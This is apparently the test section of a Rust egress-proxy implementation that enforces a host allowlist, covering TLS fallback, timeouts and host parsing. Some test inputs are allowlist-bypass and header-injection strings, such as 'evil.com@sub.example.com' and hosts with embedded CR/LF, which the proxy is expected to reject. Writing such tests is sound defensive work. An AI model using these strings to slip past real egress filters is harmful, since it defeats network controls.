            server_config: Arc::new(server_cfg),
        }
    }

    pub(crate) fn build_test_tls_connector(
        extra_roots: &[CertificateDer<'static>],
    ) -> TlsConnector {
        build_upstream_tls_connector(extra_roots).unwrap()
    }

    pub(crate) async fn spawn_tls_echo_upstream(
        server_config: Arc<rustls::ServerConfig>,
    ) -> (SocketAddr, mpsc::UnboundedReceiver<String>) {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let acceptor = TlsAcceptor::from(server_config);
        let (tx, rx) = mpsc::unbounded_channel();
        tokio::spawn(async move {
            while let Ok((stream, _)) = listener.accept().await {
                let tx = tx.clone();
                let acc = acceptor.clone();
                tokio::spawn(async move {
                    let Ok(tls_stream) = acc.accept(stream).await else {
                        return;
                    };
                    let mut reader = BufReader::new(tls_stream);
                    let mut raw = Vec::new();
                    let mut content_len = 0usize;
                    loop {
                        let mut line = String::new();
                        let n = reader.read_line(&mut line).await.unwrap_or(0);
                        if n == 0 {
                            break;
                        }
                        if let Some((k, v)) = line.split_once(':')
                            && k.trim().eq_ignore_ascii_case("content-length")
                        {
                            content_len = v.trim().parse().unwrap_or(0);
                        }
                        raw.extend_from_slice(line.as_bytes());
                        if line == "\r\n" || line == "\n" {
                            break;
                        }
                    }
                    if content_len > 0 {
                        let mut body = vec![0u8; content_len];
                        let _ = reader.read_exact(&mut body).await;
                        raw.extend_from_slice(&body);
                    }
                    let text = String::from_utf8_lossy(&raw).into_owned();
                    let _ = tx.send(text);
                    let mut tls_stream = reader.into_inner();
                    let resp =
                        "HTTP/1.1 200 OK\r\nContent-Length: 6\r\nConnection: close\r\n\r\nTLS-OK";
                    let _ = tls_stream.write_all(resp.as_bytes()).await;
                    let _ = tls_stream.flush().await;
                    let _ = tls_stream.shutdown().await;
                });
            }
        });
        (addr, rx)
    }

    #[tokio::test]
    async fn read_header_lines_and_proxy_reject_leading_blank_lines_without_panicking() {
        // 1. Unit test read_header_lines directly on CRLF, LF, and clean EOF.
        let mut r_crlf = BufReader::new(&b"\r\n"[..]);
        let err_crlf = read_header_lines(&mut r_crlf)
            .await
            .expect_err("leading CRLF must return InvalidData");
        assert_eq!(err_crlf.kind(), std::io::ErrorKind::InvalidData);

        let mut r_lf = BufReader::new(&b"\n"[..]);
        let err_lf = read_header_lines(&mut r_lf)
            .await
            .expect_err("leading LF must return InvalidData");
        assert_eq!(err_lf.kind(), std::io::ErrorKind::InvalidData);

        let mut r_eof = BufReader::new(&b""[..]);
        assert!(read_header_lines(&mut r_eof).await.unwrap().is_none());

        // 2. End-to-end against EgressProxy: leading `\r\n` and `\n` return 400 Bad Request, no panic.
        let proxy = EgressProxy::start(
            "127.0.0.1:0".parse().unwrap(),
            vec!["example.com".to_string()],
        )
        .await
        .unwrap();
        let addr = proxy.local_addr();

        for payload in [&b"\r\n"[..], &b"\n"[..]] {
            let mut s = TcpStream::connect(addr).await.unwrap();
            s.write_all(payload).await.unwrap();
            s.flush().await.unwrap();
            let mut resp = Vec::new();
            s.read_to_end(&mut resp).await.unwrap();
            let text = String::from_utf8_lossy(&resp);
            assert!(
                text.starts_with("HTTP/1.1 400 Bad Request"),
                "expected 400 for leading blank line {payload:?}, got {text:?}"
            );
        }

        // 3. Upstream sending a leading blank line to relay_http1_response replies 502 without panicking.
        let (mut up_client, up_server) = tokio::io::duplex(256);
        up_client.write_all(b"\r\n").await.unwrap();
        drop(up_client);
        let mut client_sink = Vec::new();
        let keep_alive = relay_http1_response(
            up_server,
            &mut client_sink,
            "GET",
            false,
            Duration::from_secs(2),
            Instant::now() + Duration::from_secs(5),
        )
        .await
        .unwrap();
        assert!(!keep_alive);
        assert!(
            String::from_utf8_lossy(&client_sink).starts_with("HTTP/1.1 502 Bad Gateway"),
            "unexpected sink output: {:?}",
            String::from_utf8_lossy(&client_sink)
        );
    }

    #[tokio::test]
    async fn egress_proxy_drop_cancels_active_client_tasks_promptly() {
        let proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["example.com".to_string()],
                idle_timeout: Duration::from_secs(60),
                max_tunnel_duration: Duration::from_secs(300),
                ..EgressProxyConfig::default()
            },
        )
        .await
        .unwrap();
        let addr = proxy.local_addr();

        // Hold an open client connection that sends partial headers (so handle_client is actively parked).
        let mut stalled = TcpStream::connect(addr).await.unwrap();
        stalled.write_all(b"GET http://example.com/").await.unwrap();
        stalled.flush().await.unwrap();
        tokio::time::sleep(Duration::from_millis(30)).await;

        drop(proxy);

        // The spawned client task must cancel immediately on drop, closing the peer socket cleanly.
        let mut buf = [0u8; 64];
        let res = tokio::time::timeout(Duration::from_secs(1), stalled.read(&mut buf))
            .await
            .expect("client connection must close promptly when EgressProxy is dropped");
        assert!(
            matches!(res, Ok(0) | Err(_)),
            "expected EOF/reset after proxy drop, got {res:?}"
        );
    }

    #[tokio::test]
    async fn relay_http1_response_enforces_write_timeout_on_stalled_client() {
        struct PendingForeverWriter;
        impl AsyncWrite for PendingForeverWriter {
            fn poll_write(
                self: Pin<&mut Self>,
                _cx: &mut Context<'_>,
                _buf: &[u8],
            ) -> Poll<std::io::Result<usize>> {
                Poll::Pending
            }
            fn poll_flush(
                self: Pin<&mut Self>,
                _cx: &mut Context<'_>,
            ) -> Poll<std::io::Result<()>> {
                Poll::Pending
            }
            fn poll_shutdown(
                self: Pin<&mut Self>,
                _cx: &mut Context<'_>,
            ) -> Poll<std::io::Result<()>> {
                Poll::Pending
            }
        }

        let (mut up_writer, up_reader) = tokio::io::duplex(256);
        up_writer
            .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nhello")
            .await
            .unwrap();
        drop(up_writer);

        let mut stalled_client = PendingForeverWriter;
        let started = Instant::now();
        let err = relay_http1_response(
            up_reader,
            &mut stalled_client,
            "GET",
            false,
            Duration::from_millis(80),
            Instant::now() + Duration::from_secs(5),
        )
        .await
        .expect_err("stalled client write must time out");
        assert_eq!(err.kind(), std::io::ErrorKind::TimedOut);
        assert!(
            started.elapsed() < Duration::from_secs(1),
            "write timeout took too long: {:?}",
            started.elapsed()
        );
    }

    #[tokio::test]
    async fn egress_proxy_falls_back_across_multiple_resolved_upstream_addrs() {
        // Bind and immediately drop a listener to get a guaranteed refused port as candidate #1.
        let closed_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let closed_addr = closed_listener.local_addr().unwrap();
        drop(closed_listener);

        // Candidate #2 is a live HTTP upstream server.
        let live_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let live_addr = live_listener.local_addr().unwrap();
        tokio::spawn(async move {
            if let Ok((mut s, _)) = live_listener.accept().await {
                let mut reader = BufReader::new(&mut s);
                let _ = read_header_lines(&mut reader).await;
                let _ = s
                    .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 8\r\nConnection: close\r\n\r\nFALLBACK")
                    .await;
                let _ = s.flush().await;
            }
        });

        let proxy = EgressProxy::start_with_config(
            "127.0.0.1:0".parse().unwrap(),
            EgressProxyConfig {
                allowlist: vec!["multi.example.test".to_string()],
                test_upstream_overrides: vec![closed_addr, live_addr],
                ..EgressProxyConfig::default()
            },
        )
        .await
        .unwrap();

        let mut client = TcpStream::connect(proxy.local_addr()).await.unwrap();
        client
            .write_all(
                b"GET http://multi.example.test/ping HTTP/1.1\r\nHost: multi.example.test\r\n\r\n",
            )
            .await
            .unwrap();
        let mut resp = Vec::new();
        client.read_to_end(&mut resp).await.unwrap();
        let text = String::from_utf8_lossy(&resp);
        assert!(
            text.starts_with("HTTP/1.1 200 OK") && text.ends_with("FALLBACK"),
            "expected multi-IP fallback to live upstream, got {text:?}"
        );
    }

    #[tokio::test]
    async fn egress_proxy_normalizes_trailing_fqdn_dots_before_allowlist_and_hook() {
        assert_eq!(
            parse_authority("api.example.com.:443", 443),
            Some(("api.example.com".to_string(), 443))
        );
        assert_eq!(
            parse_authority("api.example.com.", 80),
            Some(("api.example.com".to_string(), 80))
        );
        assert_eq!(parse_authority(".", 80), None);
        assert_eq!(parse_authority("...:443", 443), None);

        struct AssertNormalizedHostHook {
            seen_hdr_host: std::sync::Mutex<Option<String>>,
            seen_req_host: std::sync::Mutex<Option<String>>,
        }
        impl EgressRequestHook for AssertNormalizedHostHook {
            fn on_http_headers(
                &self,
                _context: Option<&str>,
                req: &mut EgressHttpHeaders,
            ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
                *self.seen_hdr_host.lock().unwrap() = Some(req.host.clone());
                Ok(BodyInspectionMode::Buffered)
            }
            fn on_http_request(
                &self,
                _context: Option<&str>,
                req: &mut EgressHttpRequest,
            ) -> Result<()> {
                *self.seen_req_host.lock().unwrap() = Some(req.target_host.clone());
                // Even if a hook adds a trailing dot back, proxy normalizes it before forwarding.
                req.target_host = format!("{}.", req.target_host);
                Ok(())
            }
        }

        let live_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let live_addr = live_listener.local_addr().unwrap();
        let (up_tx, mut up_rx) = mpsc::unbounded_channel::<String>();
        tokio::spawn(async move {
            if let Ok((mut s, _)) = live_listener.accept().await {
                let mut reader = BufReader::new(&mut s);
                if let Ok(Some(lines)) = read_header_lines(&mut reader).await {
                    let _ = up_tx.send(lines.concat());
                }
                let _ = s
                    .write_all(
                        b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK",
                    )
                    .await;
                let _ = s.flush().await;
            }
        });

        let hook = Arc::new(AssertNormalizedHostHook {
            seen_hdr_host: std::sync::Mutex::new(None),
            seen_req_host: std::sync::Mutex::new(None),
        });
        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.fqdn.test".to_string()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(live_addr),
                ..EgressProxyConfig::default()
            },
            Some(Arc::clone(&hook) as Arc<dyn EgressRequestHook>),
            None,
        )
        .await
        .unwrap();

        let mut client = TcpStream::connect(proxy.local_addr()).await.unwrap();
        client
            .write_all(b"GET http://api.fqdn.test./check HTTP/1.1\r\nHost: api.fqdn.test.\r\n\r\n")
            .await
            .unwrap();
        let mut resp = Vec::new();
        client.read_to_end(&mut resp).await.unwrap();
        let text = String::from_utf8_lossy(&resp);
        assert!(
            text.starts_with("HTTP/1.1 200 OK"),
            "unexpected resp: {text:?}"
        );
        assert_eq!(
            hook.seen_hdr_host.lock().unwrap().as_deref(),
            Some("api.fqdn.test")
        );
        assert_eq!(
            hook.seen_req_host.lock().unwrap().as_deref(),
            Some("api.fqdn.test")
        );
        let upstream_req = up_rx.recv().await.unwrap();
        assert!(
            upstream_req.contains("Host: api.fqdn.test\r\n"),
            "upstream Host header must not retain trailing dot: {upstream_req:?}"
        );
    }

    #[tokio::test]
    async fn parse_authority_and_proxy_enforce_rfc3986_bracketed_ipv6() {
        // Non-IPv6 bracketed hosts MUST be rejected.
        for bad in [
            "[api.example.com.]:443",
            "[api.example.com]:443",
            "[api.example.com.]",
            "[foo:bar]:443",
            "[127.0.0.1]:443",
            "[]:443",
            "[::1]extra",
            "[::1]:notaport",
        ] {
            assert_eq!(
                parse_authority(bad, 443),
                None,
                "expected bracketed non-IPv6 {bad:?} to be rejected"
            );
        }

        // Valid IPv6 bracketed hosts MUST be accepted and canonicalized.
        assert_eq!(
            parse_authority("[2001:db8::1]:443", 80),
            Some(("2001:db8::1".to_string(), 443))
        );
        assert_eq!(
            parse_authority("[::1]:8080", 80),
            Some(("::1".to_string(), 8080))
        );
        assert_eq!(parse_authority("[::1]", 80), Some(("::1".to_string(), 80)));
        assert_eq!(
            parse_authority("[2001:0DB8:0000:0000::1]:443", 443),
            Some(("2001:db8::1".to_string(), 443))
        );

        // End-to-end: CONNECT and HTTP requests with bracketed FQDN trailing dot MUST be blocked.
        let proxy = EgressProxy::start(
            "127.0.0.1:0".parse().unwrap(),
            vec!["api.example.com".to_string()],
        )
        .await
        .unwrap();
        let addr = proxy.local_addr();

        for raw_req in [
            "CONNECT [api.example.com.]:443 HTTP/1.1\r\nHost: [api.example.com.]:443\r\n\r\n",
            "GET http://[api.example.com.]:80/v1 HTTP/1.1\r\nHost: [api.example.com.]\r\n\r\n",
        ] {
            let mut client = TcpStream::connect(addr).await.unwrap();
            client.write_all(raw_req.as_bytes()).await.unwrap();
            client.flush().await.unwrap();
            let mut resp = Vec::new();
            client.read_to_end(&mut resp).await.unwrap();
            let text = String::from_utf8_lossy(&resp);
            assert!(
                text.starts_with("HTTP/1.1 403") || text.starts_with("HTTP/1.1 400"),
                "expected 400/403 for bracketed non-IPv6 request {raw_req:?}, got {text:?}"
            );
        }
    }

    #[tokio::test]
    async fn connect_upstream_tls_bounds_handshake_to_attempt_deadline_for_multi_ip_fallback() {
        let pki = generate_test_pki(&["tls-fallback.test"]);
        let connector = build_test_tls_connector(std::slice::from_ref(&pki.ca_cert));

        // Listener 1: accepts TCP immediately and stalls forever without sending TLS ServerHello.
        let stalled_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let stalled_addr = stalled_listener.local_addr().unwrap();
        let stall_task = tokio::spawn(async move {
            let mut held = Vec::new();
            while let Ok((stream, _)) = stalled_listener.accept().await {
                held.push(stream);
            }
        });

        // Listener 2: live TLS upstream server.
        let (live_addr, mut rx) = spawn_tls_echo_upstream(pki.server_config).await;

        let overall_timeout = Duration::from_millis(1200);
        let started = Instant::now();
        let mut tls_stream = connect_upstream_tls_with_timeout(
            &[stalled_addr, live_addr],
            "tls-fallback.test",
            &connector,
            overall_timeout,
        )
        .await
        .expect(
            "stalled TLS handshake on IP 1 must time out at attempt_deadline and fall back to IP 2",
        );
        let elapsed = started.elapsed();
        assert!(
            elapsed < overall_timeout,
            "fallback took {elapsed:?}, expected strictly less than overall_timeout {overall_timeout:?}"
        );

        // Verify the returned TLS stream is actually connected to Listener 2.
        tls_stream
            .write_all(b"GET /ok HTTP/1.1\r\nHost: tls-fallback.test\r\nConnection: close\r\n\r\n")
            .await
            .unwrap();
        tls_stream.flush().await.unwrap();
        let mut resp = Vec::new();
        tls_stream.read_to_end(&mut resp).await.unwrap();
        let resp_text = String::from_utf8_lossy(&resp);
        assert!(
            resp_text.ends_with("TLS-OK"),
            "unexpected TLS response: {resp_text:?}"
        );
        assert!(rx.recv().await.unwrap().contains("GET /ok HTTP/1.1"));

        // Also verify fallback to a fast-failing IP 2 completes well before overall_deadline.
        let closed_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let closed_addr = closed_listener.local_addr().unwrap();
        drop(closed_listener);

        let started2 = Instant::now();
        let none_res = connect_upstream_tls_with_timeout(
            &[stalled_addr, closed_addr],
            "tls-fallback.test",
            &connector,
            overall_timeout,
        )
        .await;
        assert!(none_res.is_none());
        let elapsed2 = started2.elapsed();
        assert!(
            elapsed2 < Duration::from_millis(1050),
            "stalled IP 1 + fast-fail IP 2 took {elapsed2:?}, should not consume full overall_timeout {overall_timeout:?}"
        );

        stall_task.abort();
    }

    #[test]
    fn ipv6_allowlist_canonicalization_wildcard_prefix_validation_and_strict_parse_authority() {
        // 1. IPv6 canonicalization matches between parse_authority, expand_allowlist, and is_host_allowed.
        let (parsed_v6, port) = parse_authority("[2606:4700:4700:0000::1111]:443", 443).unwrap();
        assert_eq!(parsed_v6, "2606:4700:4700::1111");
        assert_eq!(port, 443);

        let expanded = expand_allowlist(&[
            "[2606:4700:4700:0000::1111]:443".into(),
            "2001:0DB8:0000:0000::0002".into(),
            "https://[2606:4700:4700:0000::1001]:8443/v1".into(),
        ]);
        assert!(expanded.contains(&"2606:4700:4700::1111".to_string()));
        assert!(expanded.contains(&"2001:db8::2".to_string()));
        assert!(expanded.contains(&"2606:4700:4700::1001".to_string()));
        assert!(is_host_allowed(&parsed_v6, &expanded));
        assert!(is_host_allowed("2606:4700:4700:0000::1111", &expanded));
        assert!(is_host_allowed(
            "2606:4700:4700::1111",
            &["2606:4700:4700:0000::1111".to_string()]
        ));
        assert!(is_host_allowed(
            "2606:4700:4700::1111",
            &["[2606:4700:4700:0000::1111]".to_string()]
        ));

        // 2. Wildcard prefix validation enforces RFC 1035/1123 DNS labels.
        let wild = vec!["*.example.com".to_string()];
        assert!(is_host_allowed("api.example.com", &wild));
        assert!(is_host_allowed("a-1.b-2.example.com", &wild));
        for bad_host in [
            "evil.com@sub.example.com",
            "a..b.example.com",
            "-bad.example.com",
            "bad-.example.com",
            "sub_bad.example.com",
            "foo:bar.example.com",
            "a b.example.com",
            "a/b.example.com",
        ] {
            assert!(
                !is_host_allowed(bad_host, &wild),
                "wildcard must reject invalid host {bad_host:?}"
            );
        }

        // 3. Strict parse_authority rejects malformed ports, bare IPv6, userinfo, brackets, control chars.
        for bad in [
            "example.com:+443",
            "example.com:0",
            "example.com:00",
            "example.com:99999",
            "example.com:abc",
            "example.com:",
            ":443",
            "[2001:db8::1]:+443",
            "[2001:db8::1]:0",
            "[2001:db8::1]:99999",
            "[2001:db8::1]:",
            "2606:4700:4700::1111",
            "2606:4700:4700::1111:443",
            "user@example.com:443",
            "user:pass@example.com:443",
            "evil.com@sub.example.com:443",
            "example.com]",
            "foo[bar]:443",
            "exam\rple.com:443",
            "exam\nple.com:443",
            "exam\x00ple.com:443",
            "exam\x7fple.com:443",
            "exam ple.com:443",
            "example.com\r",
            "example.com/path",
        ] {
            assert_eq!(
                parse_authority(bad, 443),
                None,
                "parse_authority must reject {bad:?}"
            );
        }
        assert_eq!(parse_authority("example.com", 0), None);
        assert_eq!(
            parse_authority("example.com:1", 443),
            Some(("example.com".to_string(), 1))
        );
        assert_eq!(
            parse_authority("example.com:65535", 443),
            Some(("example.com".to_string(), 65535))
        );
    }

    #[tokio::test]
    async fn egress_dns_timeout_tunnel_deadline_clamp_and_fair_multi_ip_budget() {
        // 1. Fair attempt timeout calculation: 500ms floor only when remaining >= 500ms * left.
        assert_eq!(
            compute_attempt_timeout(Duration::from_millis(1200), 2),
            Duration::from_millis(600)
        );
        assert_eq!(
            compute_attempt_timeout(Duration::from_millis(400), 2),
            Duration::from_millis(200)
        );
        assert_eq!(
            compute_attempt_timeout(Duration::from_millis(2000), 10),
            Duration::from_millis(200)
        );
        assert_eq!(
            compute_attempt_timeout(Duration::from_millis(200), 1),
            Duration::from_millis(200)
        );

        // 2. Expired tunnel_deadline immediately fails DNS resolution without blocking.
        let state = ProxyState {
            allowlist: vec!["example.invalid".to_string()],
            enforce_allowlist: true,
            enforce_port_allowlist: true,
            expected_auth: None,
            allowed_ports: vec![80, 443],
            connect_allowed_ports: vec![443],
            idle_timeout: Duration::from_secs(5),
            max_tunnel_duration: Duration::from_secs(5),
            request_hook: RwLock::new(None),
            hook_context: RwLock::new(None),
            policy_blocked_count: AtomicU64::new(0),
            tls_connector: build_upstream_tls_connector(&[]).unwrap(),
            test_upstream_override: None,
            test_upstream_overrides: Vec::new(),
        };
        let expired = Instant::now() - Duration::from_millis(1);
        let started = Instant::now();
        let dns_res =
            resolve_public_target("blackhole.example.invalid", 443, &state, expired).await;
        assert_eq!(dns_res, Err("dns resolution timed out"));
        assert!(started.elapsed() < Duration::from_millis(100));

        // 3. Fair multi-IP fallback under a tight budget (< 500ms * 2):
        //    IP #1 accepts TCP and stalls TLS handshake; IP #2 is live TLS echo server.
        //    With overall_timeout = 360ms, IP #1 MUST get ~180ms (not 360ms) so IP #2 succeeds.
        let pki = generate_test_pki(&["tight-budget.test"]);
        let connector = build_test_tls_connector(std::slice::from_ref(&pki.ca_cert));

        let stalled_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let stalled_addr = stalled_listener.local_addr().unwrap();
        let stall_task = tokio::spawn(async move {
            let mut held = Vec::new();
            while let Ok((stream, _)) = stalled_listener.accept().await {
                held.push(stream);
            }
        });
        let (live_addr, mut rx) = spawn_tls_echo_upstream(pki.server_config).await;

        let tight_budget = Duration::from_millis(360);
        let started_tight = Instant::now();
        let mut tls_stream = connect_upstream_tls_with_timeout(
            &[stalled_addr, live_addr],
            "tight-budget.test",
            &connector,
            tight_budget,
        )
        .await
        .expect("tight budget (<500ms * 2) must divide evenly so IP #2 succeeds");
        assert!(
            started_tight.elapsed() < Duration::from_millis(350),
            "tight multi-IP fallback took {:?}, expected < 350ms",
            started_tight.elapsed()
        );
        tls_stream
            .write_all(
                b"GET /tight HTTP/1.1\r\nHost: tight-budget.test\r\nConnection: close\r\n\r\n",
            )
            .await
            .unwrap();
        tls_stream.flush().await.unwrap();
        let mut resp = Vec::new();
        tls_stream.read_to_end(&mut resp).await.unwrap();
        assert!(String::from_utf8_lossy(&resp).ends_with("TLS-OK"));
        assert!(rx.recv().await.unwrap().contains("GET /tight HTTP/1.1"));

        // 4. connect_upstream_tls clamps overall timeout to tunnel_deadline (<< CONNECT_TIMEOUT_SECS).
        let short_deadline = Instant::now() + Duration::from_millis(220);
        let started_clamp = Instant::now();
        let clamped_res = connect_upstream_tls(
            &[stalled_addr],
            "tight-budget.test",
            &connector,
            short_deadline,
        )
        .await;
        assert!(clamped_res.is_none());
        let clamp_elapsed = started_clamp.elapsed();
        assert!(
            clamp_elapsed < Duration::from_millis(800),
            "connect_upstream_tls ignored tunnel_deadline and waited {clamp_elapsed:?}"
        );

        // 5. connect_upstream with expired tunnel_deadline returns None immediately.
        assert!(connect_upstream(&[stalled_addr], expired).await.is_none());

        stall_task.abort();
    }
}
